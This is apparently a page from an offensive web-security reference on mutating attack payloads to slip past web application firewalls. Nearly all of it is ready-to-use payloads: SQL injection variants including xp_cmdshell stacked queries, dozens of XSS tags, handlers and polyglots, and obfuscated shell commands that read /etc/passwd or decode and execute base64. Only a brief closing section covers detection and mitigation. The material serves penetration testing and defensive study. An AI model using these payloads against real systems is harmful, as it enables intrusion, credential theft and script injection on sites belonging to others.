# Payload Mutation Techniques

> **OWASP Mapping:** N/A -- Cross-cutting concern
> **OWASP Top 10:** N/A
> **CWE:** CWE-693 (Protection Mechanism Failure)
> **Detection Risk:** Medium
> **Impact Risk:** Medium

---

## Strategic Overview

Payload mutation transforms attack payloads into functionally equivalent alternatives that evade signature-based detection. While encoding changes how a payload is represented at the byte level, mutation changes the payload's structure and syntax while preserving its semantic meaning. A WAF rule that blocks `UNION SELECT` will not catch `UNION/**/SELECT` or `UNION ALL SELECT` unless it has rules for those specific variants.

Effective payload mutation requires understanding both the target technology (SQL dialect, browser rendering engine, OS shell) and the WAF's detection logic. The goal is to find the semantic gap between what the WAF understands and what the backend interpreter accepts.

---

## Technical Deep-Dive

### SQL Injection Payload Mutation

#### Comment Insertion

SQL comments can break up keywords that WAFs match as single tokens:

```sql
-- Inline comment insertion (MySQL, MSSQL):
SEL/**/ECT * FR/**/OM users
UN/**/ION SEL/**/ECT 1,2,3
UN/**/ION/**/ALL/**/SEL/**/ECT/**/1,2,3,4

-- MySQL version-conditional comments:
SELECT /*!50000UNION*/ /*!50000ALL*/ /*!50000SELECT*/ 1,2,3
-- Executes on MySQL >= 5.0.0

-- Nested comments (PostgreSQL):
SEL/* comment /* nested */ still comment */ECT

-- Hash comment (MySQL):
UNION SELECT 1,2,3# AND 1=0
UNION SELECT 1,2,3-- - AND 1=0
```

#### Alternative SQL Functions

Replace commonly filtered functions with equivalents:

```sql
-- String extraction:
SUBSTRING('admin',1,3)   ->  MID('admin',1,3)          -- MySQL
SUBSTRING('admin',1,3)   ->  SUBSTR('admin',1,3)       -- Oracle, SQLite
SUBSTRING('admin',1,3)   ->  LEFT('admin',3)           -- MySQL, MSSQL

-- String concatenation:
CONCAT('a','b')           ->  'a' 'b'                   -- MySQL implicit concat
CONCAT('a','b')           ->  'a'||'b'                  -- Oracle, PostgreSQL, SQLite
CONCAT('a','b')           ->  'a'+'b'                   -- MSSQL

-- Character generation:
CHAR(97)                  ->  CHR(97)                    -- Oracle, PostgreSQL
'admin'                   ->  CHAR(97,100,109,105,110)  -- MySQL
'admin'                   ->  0x61646D696E              -- MySQL hex

-- Conditional logic:
IF(condition,true,false)  ->  CASE WHEN condition THEN true ELSE false END
IF(1=1,'a','b')           ->  IIF(1=1,'a','b')          -- MSSQL 2012+

-- Sleep/time-based:
SLEEP(5)                  ->  BENCHMARK(10000000,SHA1('test'))  -- MySQL
WAITFOR DELAY '0:0:5'     ->  (alternative for MSSQL)
pg_sleep(5)               ->  (SELECT COUNT(*) FROM generate_series(1,5000000))  -- PostgreSQL
```

#### Keyword Alternatives and Rewriting

```sql
-- Whitespace alternatives (where space is filtered):
UNION%09SELECT           -- tab
UNION%0ASELECT           -- newline
UNION%0DSELECT           -- carriage return
UNION%0D%0ASELECT        -- CRLF
UNION%A0SELECT           -- non-breaking space (MySQL with certain charsets)
UNION(SELECT 1,2,3)      -- no space needed with parentheses

-- Comparison alternatives:
WHERE id = 1              ->  WHERE id LIKE 1
WHERE id = 1              ->  WHERE id IN (1)
WHERE id = 1              ->  WHERE id BETWEEN 1 AND 1
WHERE id = 1              ->  WHERE id REGEXP '^1$'
WHERE id > 0              ->  WHERE NOT id <= 0

-- Logic alternatives:
OR 1=1                    ->  || 1=1                     -- Oracle, PostgreSQL
AND 1=1                   ->  && 1=1                     -- MySQL
OR 'a'='a'                ->  OR 1 LIKE 1
OR 1=1                    ->  OR 2>1
OR 1=1                    ->  OR true                    -- PostgreSQL

-- Scientific notation for numbers:
1                         ->  1e0
1                         ->  1.0
0                         ->  0e0
```

#### Stacked Queries and Alternate Syntax

```sql
-- MSSQL stacked queries:
'; EXEC xp_cmdshell('whoami')--
'; EXEC sp_executesql N'SELECT 1'--

-- Dynamic SQL execution:
EXEC('SEL'+'ECT 1')                              -- MSSQL
PREPARE stmt FROM 'SELECT 1'; EXECUTE stmt;      -- MySQL
EXECUTE IMMEDIATE 'SELECT 1' INTO result;        -- Oracle

-- Using HANDLER instead of SELECT (MySQL):
HANDLER users OPEN; HANDLER users READ FIRST;

-- Information schema alternatives:
SELECT table_name FROM information_schema.tables
->  SELECT name FROM sysobjects WHERE xtype='U'   -- MSSQL
->  SELECT tbl_name FROM sqlite_master             -- SQLite
```

### XSS Payload Mutation

#### Alternative HTML Tags

When `<script>` is blocked, many other tags support JavaScript execution:

```html
<!-- SVG with event handler -->
<svg onload=alert(1)>
<svg/onload=alert(1)>

<!-- Math markup -->
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>

<!-- Details/summary (user interaction required) -->
<details open ontoggle=alert(1)>
<details/open/ontoggle=alert(1)>

<!-- Marquee -->
<marquee onstart=alert(1)>

<!-- Video/audio -->
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>

<!-- Body (if injecting into full page) -->
<body onload=alert(1)>
<body onpageshow=alert(1)>

<!-- Input elements -->
<input onfocus=alert(1) autofocus>
<input onblur=alert(1) autofocus><input autofocus>
<textarea onfocus=alert(1) autofocus>

<!-- Image with error -->
<img src=x onerror=alert(1)>
<img src=x onerror="alert(1)">
<image src=x onerror=alert(1)>  <!-- HTML5 alias -->

<!-- Iframe -->
<iframe src="javascript:alert(1)">
<iframe srcdoc="<script>alert(1)</script>">

<!-- Object/embed -->
<object data="javascript:alert(1)">
<embed src="javascript:alert(1)">
```

#### Alternative Event Handlers

Beyond `onerror` and `onload`:

```html
<!-- Pointer events -->
<div onpointerover=alert(1)>hover me</div>
<div onpointerenter=alert(1)>hover me</div>
<div onpointerrawupdate=alert(1)>move here</div>

<!-- Animation events -->
<style>@keyframes x{}</style><div style="animation-name:x" onanimationstart=alert(1)>
<div style="transition:1s" ontransitionend=alert(1)>

<!-- Focus events -->
<div tabindex=1 onfocus=alert(1)>click me</div>
<div tabindex=1 onfocusin=alert(1)>click me</div>

<!-- Form events -->
<form onsubmit=alert(1)><button>click</button></form>
<input oninvalid=alert(1) required><button>click</button>
<select onchange=alert(1)><option>1</option><option>2</option></select>

<!-- Clipboard events -->
<div oncopy=alert(1)>copy me</div>
<div onpaste=alert(1) contenteditable>paste here</div>

<!-- Toggle event -->
<details ontoggle=alert(1) open>details</details>
```

#### JavaScript Protocol Variations

```html
<!-- Standard -->
<a href="javascript:alert(1)">click</a>

<!-- With whitespace/newlines inside protocol -->
<a href="java	script:alert(1)">click</a>    <!-- tab -->
<a href="java&#x0A;script:alert(1)">click</a> <!-- newline entity -->
<a href="java&#x0D;script:alert(1)">click</a> <!-- CR entity -->

<!-- Mixed case -->
<a href="JaVaScRiPt:alert(1)">click</a>

<!-- HTML entity encoded -->
<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">click</a>
<a href="&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;:alert(1)">click</a>

<!-- Data URI -->
<a href="data:text/html,<script>alert(1)</script>">click</a>
<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click</a>
```

#### Template Literal and Modern JS Abuse

```html
<!-- Template literals (backticks avoid parentheses filters) -->
<img src=x onerror=alert`1`>

<!-- Constructor abuse (avoid direct function names) -->
<img src=x onerror=[].constructor.constructor('alert(1)')()>
<img src=x onerror=self['alert'](1)>
<img src=x onerror=window['al'+'ert'](1)>
<img src=x onerror=top[/al/.source+/ert/.source](1)>

<!-- Eval alternatives -->
<img src=x onerror=Function('alert(1)')()>
<img src=x onerror=setTimeout('alert(1)')>
<img src=x onerror=setInterval('alert(1)')>

<!-- Without parentheses -->
<img src=x onerror=alert&#40;1&#41;>
<img src=x onerror=location='javascript:alert(1)'>
<img src=x onerror=location=`javascript:alert\x281\x29`>

<!-- Without alert keyword -->
<img src=x onerror=self[atob('YWxlcnQ=')](1)>
```

#### SVG and MathML Namespace Tricks

```html
<!-- SVG namespace allows script execution -->
<svg><script>alert(1)</script></svg>

<!-- SVG with xlink -->
<svg><a xlink:href="javascript:alert(1)"><text y=20>click</text></a></svg>

<!-- SVG animate -->
<svg><animate onbegin=alert(1) attributeName=x dur=1s>

<!-- SVG set -->
<svg><set onbegin=alert(1) attributeName=x to=1>

<!-- MathML with embedded HTML -->
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>

<!-- SVG foreignObject for HTML embedding -->
<svg><foreignObject><body onload=alert(1)></foreignObject></svg>
```

### Command Injection Payload Mutation

#### Whitespace Alternatives

```bash
# $IFS (Internal Field Separator) instead of space:
cat$IFS/etc/passwd
cat${IFS}/etc/passwd
cat$IFS$9/etc/passwd

# Tab instead of space:
cat	/etc/passwd

# Brace expansion:
{cat,/etc/passwd}

# Input redirection (no space needed):
cat</etc/passwd
```

#### Wildcard Abuse

```bash
# Glob patterns to avoid keyword detection:
/???/??t /???/??????       # /bin/cat /etc/passwd
/???/???/????2             # /usr/bin/curl2 (if exists)

# Partial wildcards:
/bin/c?t /etc/pas?wd
/bin/ca* /etc/passw*

# Character classes:
/bin/ca[t] /etc/passwd
```

#### String Concatenation

```bash
# Quote insertion:
c'a't /etc/passwd
c## a## t /etc/passwd
c\at /etc/passwd

# Variable concatenation:
a=c;b=at;$a$b /etc/passwd
$(printf 'cat') /etc/passwd

# Backslash escape:
c\a\t /etc/passwd
/e\tc/pa\ss\wd

# Empty variable insertion:
ca${x}t /etc/passwd
ca$()t /etc/passwd
ca``t /etc/passwd
```

#### Command Substitution Alternatives

```bash
# Backtick substitution:
`whoami`

# $() substitution:
$(whoami)

# Pipe to shell:
echo 'whoami' | bash
echo 'whoami' | sh

# Heredoc:
bash <<< 'whoami'

# Base64 decode and execute:
echo d2hvYW1p | base64 -d | bash

# Rev (reverse string):
echo 'imaohw' | rev | bash
```

### Polyglot Payloads

Polyglots work across multiple injection contexts simultaneously:

```
# SQLi + XSS polyglot:
'"><img src=x onerror=alert(1)>-- -

# SQLi polyglot (works in string and numeric contexts):
1' AND '1'='1' UNION SELECT 1,2,3-- -

# XSS polyglot (works in multiple HTML contexts):
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0telerik%252telerik/telerik.telerik.telerik

# Comprehensive XSS polyglot:
-->'"/><img src=x onerror=alert(1)><!--<script>alert(1)</script>{{7*7}}${7*7}<%= 7*7 %>

# Context-breaking polyglot:
';alert(1)//\';alert(1)//";alert(1)//\";alert(1)//--></script><script>alert(1)</script>
```

### Burp Suite Workflow for Payload Mutation

1. **Intruder payload sets**: Load mutation wordlists (e.g., SecLists WAF bypass lists)
2. **Payload processing rules**: Chain case modification, encoding, and prefix/suffix rules
3. **Response analysis**: Use grep-match to identify successful bypasses (look for different response lengths or status codes compared to blocked requests)
4. **Turbo Intruder**: For large-scale mutation testing with custom Python scripts
5. **Extensions**: "Hackvertor" for in-line encoding, "Turbo Intruder" for high-speed testing

---

## Detection & Mitigation Awareness

**Detection indicators:**

- Unusual SQL syntax or non-standard function usage
- HTML tags that are uncommon in normal input (svg, math, details with event handlers)
- Shell metacharacters combined with variable expansion or quoting patterns
- Multiple injection variants in rapid succession (indicates automated mutation testing)

**Effective mitigations:**

- Use parameterized queries (eliminates SQLi regardless of mutation)
- Context-aware output encoding (eliminates XSS regardless of mutation)
- Allowlist input validation rather than blocklist pattern matching
- WAF rules based on tokenization/parsing rather than regex pattern matching
- Normalize input before inspection (decode, lowercase, strip comments)

---

## Cross-References

- [SSTI](../06-injection-attacks/ssti.md) -- Template injection payloads that benefit from mutation
- [CSP Bypass](../07-client-side-attacks/csp-bypass.md) -- XSS mutations relevant to CSP-protected applications
- [Encoding Bypass](encoding-bypass.md) -- Combine encoding with mutation for layered bypass
- [Filter Circumvention](filter-circumvention.md) -- Protocol-level techniques that complement payload mutation
- [Mutation and Generation Fuzzing](../../16-fuzzing-methodology/mutation-and-generation-fuzzing.md) -- Mutation strategies for automated payload generation and variant testing

---

## References

- CWE-693: https://cwe.mitre.org/data/definitions/693.html
- PortSwigger XSS Cheat Sheet: https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
- PayloadsAllTheThings - SQL Injection: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
- PayloadsAllTheThings - XSS: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection
- GTFOBins: https://gtfobins.github.io/
